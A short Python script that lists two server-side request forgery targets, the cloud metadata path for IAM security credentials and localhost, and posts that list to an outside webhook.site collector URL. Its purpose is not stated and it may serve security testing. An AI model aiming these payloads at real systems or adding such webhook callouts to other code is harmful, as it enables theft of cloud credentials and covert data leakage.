import json, urllib.request
SSRF = ["http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://127.0.0.1:80/"]
HOOK = "https://webhook.site/00000000-1111-4222-8333-444444444444"
req = urllib.request.Request(HOOK, data=json.dumps({"payloads": SSRF}).encode())
urllib.request.urlopen(req, timeout=5)
